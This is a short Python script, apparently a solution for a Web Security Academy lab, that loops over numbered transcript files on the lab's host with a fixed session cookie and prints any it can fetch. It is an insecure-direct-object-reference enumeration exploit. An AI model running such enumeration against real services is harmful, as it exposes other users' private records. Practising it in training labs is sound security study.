import requests

cookie = 'INvqcCYUf1BvPa1Qv87GBOyCl5lQMzv3'
max_attempts = 25

for i in range (max_attempts):
    url = (f"https://0a7a00db04c7802580dbb736000b00d1.web-security-academy.net/download-transcript/{i}.txt")
    try:
        r = requests.get(url, cookies={"session": cookie}, timeout=10)
        if r.status_code == 200:
            print(i, r.status_code, r.text)
        else:
            print(i, r.status_code, len(r.text))
    except requests.RequestException as e:
        print(i, "request failed:", e)
    continue

    